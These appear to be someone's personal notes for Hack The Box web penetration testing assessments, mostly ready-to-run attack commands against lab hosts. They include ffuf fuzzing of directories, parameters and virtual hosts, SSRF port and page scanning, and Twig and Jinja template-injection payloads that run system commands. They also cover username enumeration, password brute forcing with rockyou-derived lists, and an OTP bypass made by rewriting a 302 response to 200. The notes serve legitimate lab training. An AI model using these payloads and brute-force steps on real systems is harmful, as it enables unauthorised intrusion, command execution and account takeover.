
#### HTB Web Pentester Skills Assessments to Do or Re-do 

- Web proxies 
- Info gathering 
- [Fuzzing](#fuzzing) 
- JavaScript 
- XSS 
- SQLi 
- Command injection 
- File uploads 
- [Server-side attacks](#server-side-attacks) 
- Brute forcing 
- [Authentication](#authentication) 
- Web attacks 
- File inclusion 
- API attacks 
- Common applications 


---- 

#### Fuzzing 

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://{{IP}}/FUZZ -e .php,.html,.txt,.bak,.js -v -recursion 
ffuf -u http://{{IP}}/admin/panel.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "accessID=FUZZ" -w /usr/share/seclists/Discovery/Web-Content/common.txt -v -fs 58 
ffuf -u http://{{IP}}/admin/panel.php?accessID=FUZZ -w /usr/share/seclists/Discovery/Web-Content/common.txt -mc 200 -v -fs 58 
echo "{{IP}} fuzzing_fun.htb" | sudo tee -a /etc/hosts
echo "{{IP}} hidden.fuzzing_fun.htb" | sudo tee -a /etc/hosts
ffuf -u http://fuzzing_fun.htb:39091 -H "Host: FUZZ.fuzzing_fun.htb:39091" -w /usr/share/seclists/Discovery/Web-Content/common.txt -fc 403,404
ffuf -w /usr/share/seclists/Discovery/Web-Content/common.txt -u http://hidden.fuzzing_fun.htb:39091/godeep/FUZZ -e .php,.html,.txt,.bak,.js -v -recursion
```

---- 

#### Server side attacks 

```bash 
ffuf -w /usr/share/seclists/Discovery/Web-Content/raft-small-words.txt -u {{IP}} -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "api=http://127.0.0.1/FUZZ.php" -fr "Server at 127.0.0.1 Port 80" # Check pages 
ffuf -w ./numbers.txt -u {{IP}}/ -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "api=http://127.0.0.1:FUZZ" -fr "Couldn't connect to server" # Check ports 
```

In burp | browser = `api=http://truckapi.htb/?id%3D{{['cat${IFS}/flag.txt']|filter('system')}}` for Twig 

Or `{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}` for Jinja 

---- 

#### Authentication 

```bash
grep '[[:upper:]]' rockyou.txt | grep '[[:lower:]]' | grep '[[:digit:]]' | grep -E '.{12}' > sa.txt
ffuf -w /opt/useful/seclists/Usernames/xato-net-10-million-usernames.txt -u http://{{IP}}/login.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "username=FUZZ&password=invalid" -fr "Unknown username or password."
ffuf -w ./sa.txt -u http://{{IP}}/login.php -X POST -H "Content-Type: application/x-www-form-urlencoded" -d "username={{USERNAME}}&password=FUZZ" -fr "Invalid credentials."
# OTP fuzzing is a red herring. 
```
At OTP page force open /profile.php then use Burp to change *302 Found* => **200 OK**. 

---- 

